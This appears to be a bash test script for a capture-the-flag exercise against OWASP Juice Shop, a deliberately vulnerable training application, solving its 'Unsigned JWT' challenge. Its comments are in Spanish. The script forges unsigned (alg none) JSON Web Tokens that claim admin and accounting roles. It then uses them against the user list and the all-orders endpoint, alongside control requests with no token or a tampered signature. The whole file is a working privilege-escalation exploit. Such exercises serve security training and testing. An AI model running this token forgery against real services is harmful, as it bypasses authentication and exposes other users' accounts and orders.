#!/usr/bin/env bash
# JWT sin firma (alg none) aceptado como administrador
source "$(dirname "$0")/lib.sh"
TA=$(sesion "$EMAIL_A" "$PASS_A" | token)
MALO="${TA%.*}.AAAA"
forjar(){ node -e 'const b=o=>Buffer.from(JSON.stringify(o)).toString("base64url");
console.log(b({alg:"none",typ:"JWT"})+"."+b({status:"success",data:{id:1,email:"jwtn3d@juice-sh.op",role:process.argv[1]},iat:Math.floor(Date.now()/1000)})+".")' "$1"; }
FORJADO=$(forjar admin)
PEDIDOS="$BASE/rest/order-history/orders"   # reservado al rol accounting
echo "CONTROL sin token      -> $(codigo "$BASE/api/Users")"
echo "CONTROL firma alterada -> $(codigo "$BASE/api/Users" -H "Authorization: Bearer $MALO")"
echo "ATAQUE  alg none       -> $(codigo "$BASE/api/Users" -H "Authorization: Bearer $FORJADO")  ($(claims "$FORJADO"))"
echo "CONTROL pedidos de todos, cliente A        -> $(codigo "$PEDIDOS" -H "Authorization: Bearer $TA")"
echo "IMPACTO pedidos de todos, rol forjado      -> $(codigo "$PEDIDOS" -H "Authorization: Bearer $(forjar accounting)")"
reto "Unsigned JWT"
